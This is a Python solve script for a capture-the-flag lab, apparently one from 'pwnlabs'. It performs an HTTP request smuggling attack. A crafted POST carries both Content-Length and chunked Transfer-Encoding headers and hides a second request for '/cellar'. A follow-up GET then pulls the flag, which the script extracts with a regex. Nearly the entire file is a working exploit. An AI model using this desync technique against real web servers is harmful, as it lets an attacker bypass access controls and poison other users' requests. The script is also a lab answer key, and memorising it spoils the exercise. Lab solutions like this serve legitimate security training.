"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import socket
import sys
from urllib.parse import urlsplit

url = urlsplit(sys.argv[1])
address = (url.hostname, url.port or 80)


def send(raw: bytes) -> str:
    with socket.create_connection(address, timeout=10) as connection:
        connection.sendall(raw)
        text = b""
        while part := connection.recv(65536):
            text += part
        return text.decode("utf-8", "replace")


hidden = b"0\r\n\r\nGET /cellar HTTP/1.1\r\nHost: x\r\n\r\n"
send(b"POST / HTTP/1.1\r\nHost: x\r\nConnection: close\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n%s" % (len(hidden), hidden))
print(*re.findall(r"pwnlabs\{\w+\}", send(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")))
